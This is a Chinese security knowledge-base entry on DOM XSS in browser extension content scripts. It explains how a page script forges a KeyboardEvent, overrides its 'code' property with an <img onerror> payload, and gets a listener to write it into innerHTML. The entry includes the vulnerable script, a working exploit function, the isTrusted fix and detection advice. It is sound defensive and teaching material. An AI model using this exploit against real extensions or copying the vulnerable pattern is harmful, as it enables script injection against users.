---
id: web-generic-xss-browser-extension-synthetic-keyboard-event-code-innerhtml-istrusted
title: 扩展内容脚本信任 DOM 事件属性：document.createEvent + Object.defineProperty 伪造“只读”的 KeyboardEvent.code 为 <img onerror>，写入 innerHTML 触发 XSS（防御校验 isTrusted）
type: scenario
domain: web
path: web/generic/xss
technique: browser-extension-synthetic-keyboard-event-code-innerhtml-xss
tags:
- xss
- dom-xss
- browser-extension
- chrome
- content-script
- synthetic-event
- keyboardevent
- istrusted
- innerhtml
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1431
  verified_at: '2026-12-20T16:07:18+08:00'
  notes: 已对照原文核对：document.createEvent(KeyboardEvent)+Object.defineProperty 覆盖 code(只读) + initKeyboardEvent + dispatchEvent 合成 keydown，内容脚本把 keyevent.code 写入 innerHTML 触发 XSS；isTrusted 防御与原文修复代码一致；原文为网页层演示，未实测。
url: /docs/web/generic/xss/web-generic-xss-browser-extension-synthetic-keyboard-event-code-innerhtml-istrusted/
draft: false
kb_aliases:
- 合成事件 XSS
- KeyboardEvent.code 伪造
- isTrusted 校验
- createEvent 伪造键盘事件
- Object.defineProperty 覆盖只读属性
- 内容脚本 事件监听 innerHTML XSS
- keydown 合成事件 XSS
---

## 一句话结论

Chrome 扩展内容脚本把 `keydown` 事件的 `keyevent.code` 直接写进 `innerHTML`（或任何 HTML sink）时，网页里的任何脚本都能用 `document.createEvent("KeyboardEvent")` + `Object.defineProperty(new_event, "code", {get(){...}})` 合成一个 keydown 事件、把 `code` 改成 `<img src=x onerror=alert('XSS') />` 再 `dispatchEvent`，让内容脚本的监听器把载荷写入 DOM——即使 MDN 把 `KeyboardEvent.code` 标为 Read only、即使 `initKeyboardEvent` 只能传预定义的 key code 值，合成事件的属性也可被任意覆盖；防御是在处理函数里校验 `keyevent.isTrusted`。

## 原理

- **内容脚本与网页共享 DOM 和事件**：扩展 content script 注入页面后，网页脚本可以对 `document.body` 等元素 `dispatchEvent` 合成事件，内容脚本注册的 `addEventListener("keydown", ...)` 会收到。
- **“只读属性”只约束真实事件**：`KeyboardEvent.code` 在真实键盘事件上是只读的，通常值形如 `KeyA`；但对 `document.createEvent("KeyboardEvent")` 造出来的合成事件，攻击者可以在 `dispatchEvent` 之前用 `Object.defineProperty(new_event, "code", { get: () => "<img src=x onerror=...>" })` 覆盖 getter（文章称之为 Chromium hack），随后再调用 `initKeyboardEvent(...)`。合成事件既不要求用户交互，也不校验属性格式（`code` 可以是任意字符串，不必是 `KeyA` 这类合法键码）。
- **sink**：内容脚本把 `keyevent.code` 赋给 `innerHTML`（如 `document.getElementById("last_keypress_div").innerHTML = keyevent.code;`）。原先只想显示“最后按下的键”，现在 `code` 是 HTML 字符串，被解析为元素，`onerror` 在页面上下文执行 → DOM XSS。
- **防御**：监听器首行 `if (!keyevent.isTrusted) return;`——`isTrusted` 为 `true` 才是浏览器/用户产生的事件，脚本 `dispatchEvent` 合成的事件恒为 `false`。处理 DOM 事件时始终以 `isTrusted` 作信任边界，且输出到页面用 `textContent` 而不是 `innerHTML`。

## 触发条件

- 扩展内容脚本监听页面 DOM 事件（keydown/click/input/message 等）并把事件对象上的属性（`code`/`key`/`data`/`target` 的文本等）写入 `innerHTML` 等 HTML/JS sink；
- 监听器没有校验 `event.isTrusted`（也不校验事件是否来自预期交互）；
- 目标页面（或恶意页面）的脚本可以 `dispatchEvent` 合成事件（内容脚本注入的页面均可）。

## 利用步骤

1. 审计 content script：找 `addEventListener` 且回调里把 `event.*` 写入 `innerHTML`/`outerHTML`/`document.write`/`eval` 等 sink 的代码，确认无 `isTrusted` 判断。
2. 在页面控制台（或攻击者可控页面脚本）里构造合成事件：`document.createEvent("KeyboardEvent")`。
3. 用 `Object.defineProperty(new_event, "code", { get: function(){ return "<img src=x onerror=alert('XSS') />"; } })` 覆盖 `code`，再 `new_event.initKeyboardEvent("keydown", true, true, document.defaultView, false, false, false, false, 0, 0)`。
4. `document.body.dispatchEvent(new_event)`；内容脚本的监听器把 `keyevent.code` 写入 `innerHTML`，`onerror` 执行弹窗（文章截图弹窗 “XSS”）。

## PoC

脆弱的内容脚本（文章示例）：

```js
var injected_last_key_element = document.createElement( "div" );
injected_last_key_element.innerHTML = 'Last character typed: <div id="last_keypress_div"></div>';
document.body.appendChild( injected_last_key_element );

document.body.addEventListener( "keydown", function( keyevent ) {
    document.getElementById( "last_keypress_div" ).innerHTML = keyevent.code;
});
```

利用代码：

```js
function generate_fake_key_event(target_element, key_event_type, custom_properties) {
  var new_event = document.createEvent("KeyboardEvent");
  for (var property_keyname in custom_properties)
    if (custom_properties.hasOwnProperty(property_keyname)) {
      Object.defineProperty(new_event, property_keyname, {
        get: function() { return custom_properties[property_keyname]; }
      });
      new_event.initKeyboardEvent(key_event_type, true, true, document.defaultView,
        false, false, false, false, 0, 0);
      new_event[property_keyname] = custom_properties[property_keyname];
    }
  target_element.dispatchEvent(new_event);
}
generate_fake_key_event(document.body, "keydown", {
  "code": "<img src=x onerror=alert('XSS') />"
});
```

修复：

```js
document.body.addEventListener( "keydown", function( keyevent ) {
    if( keyevent.isTrusted ) {
        document.getElementById( "last_keypress_div" ).innerHTML = keyevent.code;
    }
});
```

## 变体与关联

- 变体：现代浏览器可直接 `new KeyboardEvent("keydown")` + `Object.defineProperty(ev, "code", {...})` 再 `dispatchEvent`（原理相同）；也可以对其他事件属性（`event.key`、`event.target` 等）做同样覆盖。
- 变体：监听对象不限于 keydown——click/mouseover/input 事件的属性若进 innerHTML 同理；文章指出真实场景是后台页用内容脚本取到的事件数据做不安全操作。
- 关联 [[web-generic-xss-browser-extension-content-script-phone-regex-innerhtml-reparse]]：同为内容脚本把页面可控文本写进 innerHTML 的 DOM XSS（那条是文本节点重解析）。
- 关联 [[web-generic-browser-extension-postmessage-forged-message]]：内容脚本不信任边界另一面——不校验来源的 postMessage 伪造。
- 边界：监听器校验 `isTrusted`、或输出用 `textContent`、或用 CSP 禁止内联事件（但 content script 不受页面 CSP 限制，CSP 只作用于页面 DOM 的 sink 执行）时不可利用。

## 检测与防御

- 防御：DOM 事件监听器处理逻辑加 `if (!event.isTrusted) return;`；不要用事件属性字符串拼 HTML，输出改 `textContent`/`setAttribute`；内容脚本注入的 UI 元素与页面数据隔离；CSP 可作纵深（对页面内联脚本/事件）。
- 检测：SAST 搜 content script 里的 `innerHTML`/`outerHTML`/`document.write` 与 `event.` 的组合；审查 `addEventListener` 回调缺少 `isTrusted`；动态运行时监控页面脚本 `document.createEvent`/`dispatchEvent` 合成事件。
- 分析侧：看到内容脚本监听 DOM 事件并用事件字段渲染 → 先试合成事件覆盖属性；`isTrusted` 是唯一可靠的“用户生成”标志。
